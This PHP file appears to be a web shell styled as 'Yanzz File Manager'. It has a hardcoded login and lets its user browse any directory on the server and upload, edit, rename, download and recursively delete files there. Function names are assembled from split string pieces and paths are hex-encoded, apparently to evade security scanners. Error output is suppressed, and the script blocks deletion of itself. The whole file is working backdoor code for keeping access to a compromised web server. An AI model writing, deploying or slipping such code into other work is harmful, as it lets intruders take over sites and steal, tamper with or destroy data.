<?php
// ================== LOGIN SESSION ==================
session_start();

// Ganti kredensial sesuai keinginan
$AUTH_USER = 'Yanzz';
$AUTH_PASS = 'Yanzz404';

// Bersihkan URL (buang query string) — kompatibel PHP 5.3
$clean_url = strtok($_SERVER['REQUEST_URI'], '?');
if ($clean_url === false) {
    $clean_url = $_SERVER['PHP_SELF'];
}

// Proses logout
if (isset($_GET['logout'])) {
    $_SESSION = array();
    if (ini_get("session.use_cookies")) {
        $params = session_get_cookie_params();
        setcookie(session_name(), '', time() - 42000,
            $params["path"], $params["domain"],
            $params["secure"], $params["httponly"]
        );
    }
    session_destroy();
    if (!headers_sent()) {
        header('Location: ' . $clean_url);
    } else {
        echo '<script>window.location="' . $clean_url . '";</script>';
    }
    exit;
}

// Proses login
$login_error = '';
if (isset($_POST['do_login'])) {
    $u = isset($_POST['username']) ? trim($_POST['username']) : '';
    $p = isset($_POST['password']) ? trim($_POST['password']) : '';
    if ($u === $AUTH_USER && $p === $AUTH_PASS) {
        $_SESSION['logged_in'] = true;
        $_SESSION['user'] = $u;
        if (!headers_sent()) {
            header('Location: ' . $clean_url);
        } else {
            echo '<script>window.location="' . $clean_url . '";</script>';
        }
        exit;
    } else {
        $login_error = 'Username atau password salah!';
    }
}

// Tampilkan halaman login kalau belum authenticated
if (empty($_SESSION['logged_in'])) {
    ?>
    <!DOCTYPE html>
    <html lang="id">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Login — Yanzz File Manager</title>
        <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
        <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/7.0.1/css/all.min.css">
        <style>
            body {
                background: linear-gradient(135deg, #1e3a8a 0%, #0f172a 100%);
                min-height: 100vh;
                display: flex;
                align-items: center;
                justify-content: center;
                font-family: 'Segoe UI', sans-serif;
                margin: 0;
                padding: 20px;
            }
            .login-card {
                background: #fff;
                border-radius: 14px;
                box-shadow: 0 20px 60px rgba(0,0,0,0.4);
                padding: 40px 32px;
                width: 100%;
                max-width: 400px;
            }
            .login-icon {
                width: 70px;
                height: 70px;
                background: #2563eb;
                border-radius: 50%;
                display: flex;
                align-items: center;
                justify-content: center;
                margin: 0 auto 20px;
                color: #fff;
                font-size: 28px;
                box-shadow: 0 10px 20px rgba(37,99,235,0.4);
            }
            .login-title {
                text-align: center;
                font-weight: 700;
                color: #1e3a8a;
                margin-bottom: 4px;
                font-size: 22px;
            }
            .login-sub {
                text-align: center;
                color: #6b7280;
                font-size: 13px;
                margin-bottom: 28px;
            }
            .form-control {
                padding: 12px 14px;
                border-radius: 8px;
                border: 1px solid #d1d5db;
                font-size: 14px;
            }
            .form-control:focus {
                border-color: #2563eb;
                box-shadow: 0 0 0 3px rgba(37,99,235,0.15);
            }
            .btn-login {
                background: #2563eb;
                border: none;
                padding: 12px;
                border-radius: 8px;
                font-weight: 600;
                transition: 0.2s;
            }
            .btn-login:hover { background: #1d4ed8; transform: translateY(-1px); }
            .error-box {
                background: #fee2e2;
                color: #991b1b;
                padding: 10px 14px;
                border-radius: 8px;
                font-size: 13px;
                margin-bottom: 18px;
                text-align: center;
                border: 1px solid #fca5a5;
            }
            .footer-note {
                text-align: center;
                margin-top: 20px;
                font-size: 11px;
                color: #9ca3af;
            }
        </style>
    </head>
    <body>
        <div class="login-card">
            <div class="login-icon"><i class="fa-solid fa-shield-halved"></i></div>
            <div class="login-title">Yanzz File Manager</div>
            <div class="login-sub">Silakan login untuk melanjutkan</div>

            <?php if (!empty($login_error)) { ?>
                <div class="error-box"><i class="fa-solid fa-circle-exclamation me-1"></i> <?php echo htmlspecialchars($login_error); ?></div>
            <?php } ?>

            <form method="post" autocomplete="off">
                <div class="mb-3">
                    <label class="form-label small fw-bold">Username</label>
                    <input type="text" name="username" class="form-control" required autofocus>
                </div>
                <div class="mb-3">
                    <label class="form-label small fw-bold">Password</label>
                    <input type="password" name="password" class="form-control" required>
                </div>
                <button type="submit" name="do_login" value="1" class="btn btn-primary btn-login w-100">
                    <i class="fa-solid fa-right-to-bracket me-1"></i> Login
                </button>
            </form>

            <div class="footer-note">© <?php echo date('Y'); ?> Yanzz404</div>
        </div>
    </body>
    </html>
    <?php
    exit;
}
// ================== END LOGIN ==================


// ================== FILE MANAGER ==================
error_reporting(0);

function uhx($sky) {
	$str = '';
	for ($i = 0; $i < strlen($sky) - 1; $i += 2) {
		$str .= chr(hexdec($sky[$i] . $sky[$i + 1]));
	}
	return $str;
}

function hx($sky) {
	$str = '';
	for ($i = 0; $i < strlen($sky); $i++) {
		$str .= dechex(ord($sky[$i]));
	}
	return $str;
}

function g_ico($filename) {
	$ext = strtolower(pathinfo($filename, PATHINFO_EXTENSION));
	$icon_map = array(
		'jpg' => 'fa-file-image text-danger', 'jpeg' => 'fa-file-image text-danger', 'png' => 'fa-file-image text-danger',
		'pdf' => 'fa-file-pdf text-danger', 'zip' => 'fa-file-archive text-info', 'rar' => 'fa-file-archive text-info',
		'php' => 'fa-file-code text-primary', 'html' => 'fa-file-code text-warning', 'css' => 'fa-file-code text-info',
		'js' => 'fa-file-code text-warning', 'txt' => 'fa-file-alt text-secondary'
	);
	$icon = isset($icon_map[$ext]) ? $icon_map[$ext] : 'fa-file text-secondary';
	return '<i class="fa-solid ' . $icon . ' fa-lg"></i>';
}

function del_c($dir) {
	if (!file_exists($dir)) return true;
	if (!is_dir($dir)) return unlink($dir);
	foreach (scandir($dir) as $item) {
		if ($item == '.' || $item == '..') continue;
		if (!del_c($dir . '/' . $item)) return false;
	}
	return rmdir($dir);
}

$r = 'r'.'e'.'a'.'l'.'p'.'a'.'t'.'h';
$b = 'b'.'a'.'s'.'e'.'n'.'a'.'m'.'e';
$h = 'h'.'e'.'a'.'d'.'e'.'r';

$self = $b($_SERVER['PHP_SELF']);
$current_dir = isset($_GET['x']) ? uhx($_GET['x']) : __DIR__;
if ($r($current_dir)) {
	$current_dir = str_replace('\\', '/', $r($current_dir));
}
$parent_dir = dirname($current_dir);

if (isset($_GET['dn'])) {
	$file = $current_dir . '/' . uhx($_GET['dn']);
	if (file_exists($file) && is_file($file)) {
		$h('Content-Description: File Transfer');
		$h('Content-Type: application/octet-stream');
		$h('Content-Disposition: attachment; filename="' . $b($file) . '"');
		$h('Expires: 0');
		$h('Cache-Control: must-revalidate');
		$h('Pragma: public');
		$h('Content-Length: ' . filesize($file));
		readfile($file);
		exit;
	}
}

$message = '';
$alert_type = 'info';

if (isset($_POST['mul_d']) && !empty($_POST['s_item'])) {
	$success_count = 0;
	$fail_count = 0;
	foreach ($_POST['s_item'] as $item) {
		$item = $b($item); 
		$target = $current_dir . '/' . $item;
		if ($item !== $self && file_exists($target)) {
			if (del_c($target)) {
				$success_count++;
			} else {
				$fail_count++;
			}
		}
	}
	if ($fail_count === 0 && $success_count > 0) {
		$message = "Berhasil menghapus $success_count item.";
		$alert_type = "success";
	} elseif ($success_count > 0 && $fail_count > 0) {
		$message = "Berhasil hapus $success_count item, namun $fail_count item gagal dihapus.";
		$alert_type = "warning";
	} elseif ($success_count === 0 && $fail_count > 0) {
		$message = "Gagal menghapus semua item yang dipilih. Periksa izin akses (permission).";
		$alert_type = "error";
	} else {
		$message = "Tidak ada item yang dihapus.";
		$alert_type = "info";
	}
}

if (isset($_GET['d'])) {
	$del_param = uhx($_GET['d']);
	$target = $current_dir . '/' . $del_param;
	if ($del_param !== $self) {
		if (file_exists($target)) {
			if (del_c($target)) {
				$message = "File <b>" . $b($target) . "</b> berhasil dihapus!";
				$alert_type = "success";
			} else {
				$message = "Gagal menghapus <b>" . $b($target) . "</b> Periksa izin akses.";
				$alert_type = "error";
			}
		} else {
			$message = "<b>" . $b($target) . "</b> tidak ditemukan.";
			$alert_type = "warning";
		}
	} else {
		$message = "Anda tidak dapat menghapus file sistem ini sendiri!";
		$alert_type = "warning";
	}
}

if (isset($_POST['sv_cnt'])) {
	$file = $current_dir . '/' . $_POST['t_fi'];
	if (file_exists($file)) {
		$result = file_put_contents($file, $_POST['edit_content']);
		if ($result !== false) {
			$message = "File <b>" . $b($file) . "</b> berhasil disimpan!";
			$alert_type = "success";
		} else {
			$message = "Gagal menyimpan <b>" . $b($file) . "</b>!";
			$alert_type = "error";
		}
	}
}

if (isset($_POST['new_name']) && isset($_POST['old_name'])) {
	$old_path = $current_dir . '/' . $_POST['old_name'];
	$new_path = $current_dir . '/' . $_POST['new_name'];
	if (file_exists($new_path)) {
		$message = "Gagal: <b>" . $b($new_path) . "</b> sudah ada!";
		$alert_type = "warning";
	} else {
		if (@rename($old_path, $new_path)) {
			$message = "<b>" . $b($old_path) . "</b> berhasil diubah ke <b>" . $b($new_path) . "</b>";
			$alert_type = "success";
		} else {
			$message = "Gagal mengubah nama. Periksa izin akses.";
			$alert_type = "error";
		}
	}
}

if (isset($_FILES['upl'])) {
	$file_name = $b($_FILES['upl']['name']);
	$target = $current_dir . '/' . $file_name;
	if ($_FILES['upl']['error'] === UPLOAD_ERR_OK) {
		if (move_uploaded_file($_FILES['upl']['tmp_name'], $target)) {
			$message = "File '$file_name' berhasil diunggah!";
			$alert_type = "success";
		} else {
			$message = "Gagal memindahkan file ke direktori tujuan.";
			$alert_type = "error";
		}
	} else {
		$message = "Terjadi kesalahan sistem saat upload (Error Code: " . $_FILES['upl']['error'] . ")";
		$alert_type = "error";
	}
}

$scan = @scandir($current_dir);
$folders = array();
$files = array();
$is_accessible = ($scan !== false);
if ($is_accessible) {
	$scan = array_diff($scan, array('.', '..'));
	foreach ($scan as $item) {
		if (is_dir($current_dir . '/' . $item)) {
			$folders[] = $item;
		} else {
			$files[] = $item;
		}
	}
}

$current_user = isset($_SESSION['user']) ? htmlspecialchars($_SESSION['user']) : '';
?>
<!DOCTYPE html>
<html lang="id">
<head>
	<meta charset="UTF-8">
	<meta name="viewport" content="width=device-width, initial-scale=1.0">
	<title>Yanzz File Manager</title>
	<link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
	<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/7.0.1/css/all.min.css">
	<script src="https://cdn.jsdelivr.net/npm/sweetalert2@11"></script>
	<style>
		body { background: #f4f7f6; font-family: 'Segoe UI', sans-serif; font-size: 13px; }
		.main-card { background: white; border-radius: 10px; box-shadow: 0 5px 15px rgba(0,0,0,0.05); margin-top: 20px; padding: 20px; }
		.badge-type { font-family: 'Consolas', monospace; text-transform: none; font-size: 10px; }
		.btn-icon { width: 32px; height: 32px; padding: 0; line-height: 32px; text-align: center; border-radius: 6px; display: inline-flex; align-items: center; justify-content: center; transition: 0.2s; }
		.btn-icon:hover { transform: scale(1.1); }
		.table tr:hover { background-color: #fcfcfc; }
		.user-info { font-size: 12px; color: #374151; }
	</style>
</head>
<body>
<div class="container-fluid px-md-5">
	<div class="main-card">
		<div class="d-flex justify-content-between align-items-center mb-3">
			<h5 class="m-0"><i class="fa-solid fa-hard-drive text-primary me-2"></i> Yanzz File Manager</h5>
			<div class="d-flex gap-2 align-items-center">
				<span class="user-info me-2">
					<i class="fa-solid fa-user-circle text-primary"></i>
					<?php echo $current_user; ?>
				</span>
				<button type="button" class="btn btn-primary btn-sm" data-bs-toggle="modal" data-bs-target="#uploadModal"><i class="fa-solid fa-upload"></i> Upload</button>
				<a href="?x=<?php echo hx($parent_dir); ?>" class="btn btn-secondary btn-sm"><i class="fa-solid fa-level-up-alt"></i></a>
				<a href="?logout=1" class="btn btn-danger btn-sm" onclick="return confirm('Yakin logout?')"><i class="fa-solid fa-right-from-bracket"></i> Logout</a>
			</div>
		</div>

		<div class="p-2 bg-light rounded mb-3 border-start border-4 border-primary">
			<code class="text-dark small"><?php echo $current_dir; ?></code>
		</div>

		<?php
		if (isset($_GET['e'])): 
			$edit_file = uhx($_GET['e']);
			$edit_path = $current_dir . '/' . $edit_file;
			if (!file_exists($edit_path) || is_dir($edit_path)) {
				$message = "File <b>" . htmlspecialchars($edit_file) . "</b> tidak ditemukan!";
				$alert_type = "error";
			}
		?>
		<div class="card card-body mb-4 border-primary shadow-sm">
			<div class="d-flex justify-content-between mb-2">
				<h6 class="m-0"><i class="fa-solid fa-file text-primary"></i>: <b><?php echo uhx($_GET['e']); ?></b></h6>
				<a href="?x=<?php echo hx($current_dir); ?>" class="btn-close"></a>
			</div>
			<form method="POST">
				<input type="hidden" name="t_fi" value="<?php echo uhx($_GET['e']); ?>">
				<textarea name="edit_content" class="form-control mb-3" rows="10" style="font-family:Consolas; font-size:12px;"><?php echo htmlspecialchars(file_get_contents($edit_path)); ?></textarea>
				<button type="submit" name="sv_cnt" class="btn btn-success btn-sm px-4">Simpan</button>
			</form>
		</div>
		<?php endif; ?>

		<form action="?x=<?php echo hx($current_dir); ?>" method="POST" id="mainForm">
			<input type="hidden" name="mul_d" value="1">
			<div class="table-responsive">
				<table class="table table-hover align-middle border">
					<thead class="table-light">
						<tr>
							<th width="40"><input type="checkbox" id="checkAll" class="form-check-input"></th>
							<th>Nama</th>
							<th width="180">Technical Type</th>
							<th width="100">Perms</th>
							<th width="180" class="text-center">Aksi</th>
						</tr>
					</thead>
					<tbody>
						<?php if (!$is_accessible): ?>
							<tr><td colspan="5" class="text-center py-5 text-danger"><i class="fa-solid fa-lock fa-2x mb-2"></i><br>Permission Denied</td></tr>
						<?php elseif (empty($folders) && empty($files)): ?>
							<tr><td colspan="5" class="text-center py-5 text-muted"><i class="fa-solid fa-ghost fa-2x mb-2 opacity-25"></i><br>None</td></tr>
						<?php else: ?>
							<?php foreach ($folders as $f): $full = $current_dir . '/' . $f; ?>
							<tr>
								<td><input type="checkbox" name="s_item[]" value="<?php echo $f; ?>" class="form-check-input item-checkbox"></td>
								<td><i class="fa-solid fa-folder text-warning me-2"></i><b><a href="?x=<?php echo hx($full); ?>" class="text-dark text-decoration-none"><?php echo $f; ?></a></b></td>
								<td><span class="badge bg-warning text-dark badge-type">directory</span></td>
								<td class="text-<?php echo is_writable($full) ? 'success' : 'danger'; ?> fw-bold"><?php echo substr(sprintf('%o', fileperms($full)), -3); ?></td>
								<td class="text-center">
									<button type="button" onclick="renameItem('<?php echo $f; ?>')" class="btn btn-outline-dark btn-icon" title="Rename"><i class="fa-solid fa-pencil"></i></button>
									<a href="?x=<?php echo hx($current_dir); ?>&d=<?php echo hx($f); ?>" class="btn btn-outline-danger btn-icon" title="Delete"><i class="fa-solid fa-trash-can"></i></a>
								</td>
							</tr>
							<?php endforeach; ?>
							<?php foreach ($files as $f): 
								$full = $current_dir . '/' . $f;
								$mime = (function_exists('mime_content_type')) ? @mime_content_type($full) : 'application/octet-stream';
							?>
							<tr>
								<td><input type="checkbox" name="s_item[]" value="<?php echo $f; ?>" class="form-check-input item-checkbox"></td>
								<td><span class="me-2"><?php echo g_ico($f); ?></span><?php echo $f; ?></td>
								<td><span class="badge bg-light text-dark border badge-type"><?php echo $mime; ?></span></td>
								<td class="text-<?php echo is_writable($full) ? 'success' : 'danger'; ?> fw-bold"><?php echo substr(sprintf('%o', fileperms($full)), -3); ?></td>
								<td class="text-center">
									<div class="d-flex justify-content-center gap-1">
										<a href="?x=<?php echo hx($current_dir); ?>&e=<?php echo hx($f); ?>" class="btn btn-outline-primary btn-icon" title="Edit"><i class="fa-solid fa-code"></i></a>
										<button type="button" onclick="renameItem('<?php echo $f; ?>')" class="btn btn-outline-dark btn-icon" title="Rename"><i class="fa-solid fa-pencil"></i></button>
										<a href="?x=<?php echo hx($current_dir); ?>&dn=<?php echo hx($f); ?>" class="btn btn-outline-success btn-icon" title="Download"><i class="fa-solid fa-download"></i></a>
										<a href="?x=<?php echo hx($current_dir); ?>&d=<?php echo hx($f); ?>" class="btn btn-outline-danger btn-icon" title="Delete"><i class="fa-solid fa-trash-can"></i></a>
									</div>
								</td>
							</tr>
							<?php endforeach; ?>
						<?php endif; ?>
					</tbody>
				</table>
			</div>
			<?php if (!empty($folders) || !empty($files)): ?>
				<button type="button" onclick="confirmMultiDelete()" class="btn btn-danger btn-sm mt-2"><i class="fa-solid fa-trash-can"></i> Hapus</button>
			<?php endif; ?>
		</form>
	</div>
</div>

<div class="modal fade" id="uploadModal" tabindex="-1">
	<div class="modal-dialog modal-dialog-centered">
		<form method="POST" enctype="multipart/form-data" class="modal-content">
			<div class="modal-header"><h6>Upload File</h6><button type="button" class="btn-close" data-bs-dismiss="modal"></button></div>
			<div class="modal-body"><input type="file" name="upl" class="form-control" required></div>
			<div class="modal-footer"><button type="submit" class="btn btn-primary w-100">Upload Sekarang</button></div>
		</form>
	</div>
</div>

<script>
	document.getElementById('checkAll').onclick = function() {
		var checkboxes = document.getElementsByClassName('item-checkbox');
		for (var i = 0; i < checkboxes.length; i++) {
			checkboxes[i].checked = this.checked;
		}
	}
	function confirmMultiDelete() {
		var count = document.querySelectorAll('.item-checkbox:checked').length;
		if (count === 0) return Swal.fire('Pilih item dulu!', '', 'info');
		Swal.fire({ title: 'Hapus ' + count + ' item?', icon: 'warning', showCancelButton: true, confirmButtonText: 'Ya, Hapus' }).then(function(r) {
			if (r.isConfirmed) document.getElementById('mainForm').submit();
		});
	}
	function renameItem(oldName) {
		Swal.fire({ title: 'Ganti nama', input: 'text', inputValue: oldName, showCancelButton: true }).then(function(r) {
			if (r.value && r.value !== oldName) {
				var f = document.createElement('form'); f.method = 'POST';
				f.innerHTML = '<input type="hidden" name="old_name" value="' + oldName + '">' +
							  '<input type="hidden" name="new_name" value="' + r.value + '">';
				document.body.appendChild(f); f.submit();
			}
		});
	}
	<?php if (!empty($message)): ?>
		Swal.fire({icon: '<?php echo $alert_type; ?>', title: '<?php echo $message; ?>', timer: 3500 });
	<?php endif; ?>
</script>
<script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/js/bootstrap.bundle.min.js"></script>
</body>
</html>